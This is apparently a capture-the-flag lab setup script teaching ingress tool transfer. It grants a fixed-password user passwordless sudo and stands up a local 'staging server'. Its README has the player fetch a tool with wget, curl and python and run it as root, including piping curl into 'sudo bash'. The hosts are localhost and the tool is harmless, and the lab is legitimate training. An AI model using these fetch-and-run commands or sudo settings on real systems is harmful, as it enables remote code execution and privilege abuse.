#!/bin/bash
set -euo pipefail
PLAYER="player"; PASS="Player@123"
FLAG="HACKTIFY{INGRESS_TOOL_TRANSFER_$(hostname|sha256sum|cut -c1-8)}"
id "$PLAYER" &>/dev/null || { useradd -m -s /bin/bash "$PLAYER"; echo "$PLAYER:$PASS"|chpasswd; }
echo "$PLAYER ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/player-t1105; chmod 440 /etc/sudoers.d/player-t1105
mkdir -p /root/.flags && chmod 700 /root/.flags
echo "$FLAG" > /root/.flags/flag.txt && chmod 644 /root/.flags/flag.txt
# Simulate "attacker's staging server" with a tool to download
mkdir -p /opt/attacker-server
cat > /opt/attacker-server/tool.sh << 'TOOLEOF'
#!/bin/bash
# "Transferred tool" — simulates downloaded implant/toolkit
echo "[*] Tool executing on $(hostname) as $(id)"
echo "[*] System: $(uname -a)"
cat /root/.flags/flag.txt 2>/dev/null || echo "[!] Flag requires elevation"
TOOLEOF
chmod 755 /opt/attacker-server/tool.sh
# Start a simple HTTP server to serve the tool
cat > /tmp/start_staging.sh << 'SRVEOF'
#!/bin/bash
cd /opt/attacker-server
python3 -m http.server 9191 &
echo $! > /tmp/staging_pid.txt
echo "[+] Staging server on port 9191 (PID: $!)"
SRVEOF
chmod +x /tmp/start_staging.sh
cat > /home/$PLAYER/README.txt << 'RMEOF'
=== T1105 Ingress Tool Transfer ===
Login  : player / Player@123
Goal   : Download an attacker tool from a remote staging server and execute it.
Step 1 : Start staging server: bash /tmp/start_staging.sh
Step 2 : Transfer the tool using multiple methods:
         wget http://localhost:9191/tool.sh -O /tmp/tool.sh
         curl -o /tmp/tool.sh http://localhost:9191/tool.sh
         python3 -c "import urllib.request; urllib.request.urlretrieve('http://localhost:9191/tool.sh','/tmp/t.sh')"
Step 3 : Execute: sudo bash /tmp/tool.sh
Step 4 : Also try in-memory execution (no file on disk):
         curl -s http://localhost:9191/tool.sh | sudo bash
RMEOF
chown $PLAYER:$PLAYER /home/$PLAYER/README.txt
echo "[+] T1105 setup complete."
